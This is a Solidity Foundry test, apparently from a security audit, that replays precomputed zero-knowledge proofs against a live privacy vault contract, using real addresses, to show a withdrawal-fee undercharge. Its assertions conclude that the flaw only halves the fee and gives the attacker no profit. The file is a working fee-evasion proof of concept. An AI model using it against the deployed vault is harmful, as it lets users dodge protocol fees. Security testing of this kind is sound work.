// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "./FeeProofData.sol";

interface Vm {
    function prank(address) external;
    function roll(uint256) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}
interface IVault {
    struct Proof {
        uint256[2] pA; uint256[2][2] pB; uint256[2] pC; bytes32 root;
        bytes32[2] inputNullifiers; bytes32[2] outputCommitments;
        uint256 publicAmount; bytes32 extDataHash;
    }
    struct ExtData {
        address recipient; int256 extAmount; address feeRecipient; uint256 fee;
        bytes encryptedOutput1; bytes encryptedOutput2; bytes32 swapParamsHash;
    }
    function transact(uint256 assetId, uint32 inEpoch, Proof calldata args, ExtData calldata extData) external payable;
    function nextIndex(uint256) external view returns (uint32);
    function getLastRoot(uint256) external view returns (bytes32);
    function isKnownRoot(uint256, bytes32) external view returns (bool);
    function withdrawFeeBps() external view returns (uint256);
    function calculatePublicAmount(int256, uint256) external pure returns (uint256);
}

contract FeeUnderchargeLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    address constant VAULT = 0xf54013b8BE8fdFcF0CD1fD727c803F16c2450736;
    address constant FEE_RECIPIENT = 0x6cEE2DC8A42A5AA3f28799ea8Ebd23Ea5e07cc08;
    address constant WHALE = 0xBeEff033F34C046626B8D0A041844C5d1A5409dd;
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    uint256 constant ASSET = FeeProofData.ASSET;

    // Re-derivation at live state: attacker brings OWN 1000 USDG capital.
    // Same exact PoC proofs as wave_10 (root/tree unchanged at live pin).
    function test_LiveFeeUnderchargeIsDiscountNotProfit() public {
        uint256 treeId = uint256(keccak256(abi.encode(ASSET, uint32(0))));
        require(IVault(VAULT).withdrawFeeBps() == 50, "fee rate changed");
        require(IVault(VAULT).nextIndex(treeId) == 690, "tree advanced; proofs stale");
        require(IVault(VAULT).getLastRoot(treeId) == FeeProofData.DEP_ROOT, "root changed");
        require(IVault(VAULT).isKnownRoot(treeId, FeeProofData.DEP_ROOT), "dep root not known");

        // Fund attacker's own working capital (external holder -> attacker).
        uint256 preFundingAttacker = IERC20(USDG).balanceOf(ATTACKER);
        vm.prank(WHALE);
        IERC20(USDG).transfer(ATTACKER, FeeProofData.V);
        uint256 attackerStart = IERC20(USDG).balanceOf(ATTACKER);
        require(attackerStart == preFundingAttacker + FeeProofData.V, "funding");

        // Deposit V=1000 USDG
        IVault.Proof memory dp = IVault.Proof({
            pA: [FeeProofData.DEP_PA0, FeeProofData.DEP_PA1],
            pB: [[FeeProofData.DEP_PB00, FeeProofData.DEP_PB01],[FeeProofData.DEP_PB10, FeeProofData.DEP_PB11]],
            pC: [FeeProofData.DEP_PC0, FeeProofData.DEP_PC1],
            root: FeeProofData.DEP_ROOT,
            inputNullifiers: [FeeProofData.DEP_NULL0, FeeProofData.DEP_NULL1],
            outputCommitments: [FeeProofData.DEP_OUT0, FeeProofData.DEP_OUT1],
            publicAmount: FeeProofData.DEP_PUBLIC_AMOUNT,
            extDataHash: FeeProofData.DEP_EXTDATA_HASH
        });
        IVault.ExtData memory de = IVault.ExtData({
            recipient: ATTACKER, extAmount: int256(FeeProofData.V), feeRecipient: ATTACKER, fee: 0,
            encryptedOutput1: hex"1234", encryptedOutput2: hex"", swapParamsHash: bytes32(0)
        });
        vm.prank(ATTACKER);
        IERC20(USDG).approve(VAULT, type(uint256).max);
        vm.prank(ATTACKER);
        IVault(VAULT).transact(ASSET, 0, dp, de);
        require(IERC20(USDG).balanceOf(ATTACKER) == preFundingAttacker, "deposit");

        uint256 feeRecBefore = IERC20(USDG).balanceOf(FEE_RECIPIENT);
        uint256 vaultBeforeWd = IERC20(USDG).balanceOf(VAULT);

        IVault.Proof memory wp = IVault.Proof({
            pA: [FeeProofData.WD_PA0, FeeProofData.WD_PA1],
            pB: [[FeeProofData.WD_PB00, FeeProofData.WD_PB01],[FeeProofData.WD_PB10, FeeProofData.WD_PB11]],
            pC: [FeeProofData.WD_PC0, FeeProofData.WD_PC1],
            root: FeeProofData.WD_ROOT,
            inputNullifiers: [FeeProofData.WD_NULL0, FeeProofData.WD_NULL1],
            outputCommitments: [FeeProofData.WD_OUT0, FeeProofData.WD_OUT1],
            publicAmount: FeeProofData.WD_PUBLIC_AMOUNT,
            extDataHash: FeeProofData.WD_EXTDATA_HASH
        });
        IVault.ExtData memory we = IVault.ExtData({
            recipient: ATTACKER, extAmount: -int256(FeeProofData.AMT), feeRecipient: ATTACKER, fee: FeeProofData.FEE,
            encryptedOutput1: hex"1234", encryptedOutput2: hex"", swapParamsHash: bytes32(0)
        });
        vm.prank(ATTACKER);
        IVault(VAULT).transact(ASSET, 0, wp, we);

        uint256 attackerEnd = IERC20(USDG).balanceOf(ATTACKER);
        uint256 feePaid = IERC20(USDG).balanceOf(FEE_RECIPIENT) - feeRecBefore;
        uint256 vaultAfterWd = IERC20(USDG).balanceOf(VAULT);
        uint256 expectedSplitFee = (FeeProofData.AMT * 50) / 10000;
        uint256 normalFee = (FeeProofData.V * 50) / 10000;

        emit log_named_uint("attacker_start_after_funding_base", attackerStart);
        emit log_named_uint("attacker_end_base", attackerEnd);
        emit log_named_uint("fee_paid_base", feePaid);
        emit log_named_uint("normal_fee_on_full_V_base", normalFee);
        emit log_named_uint("fee_saving_vs_normal_base", normalFee - feePaid);

        require(feePaid == expectedSplitFee, "fee");
        require(feePaid == 2500000 && normalFee == 5000000, "fee arithmetic");
        require(attackerEnd < attackerStart, "absolute net is a LOSS");
                // Wait: attacker end = V - feePaid = 997.5; start = V = 1000; loss = 2.5 = feePaid.
        require(attackerStart - attackerEnd == feePaid, "loss equals paid protocol fee");
        require(attackerEnd == preFundingAttacker + FeeProofData.V - feePaid, "end = pre + V - fee");
        require(vaultAfterWd + FeeProofData.V == vaultBeforeWd, "vault USDG conserved (deposit minus withdrawal)");
    }
    event log_named_uint(string key, uint256 val);
}
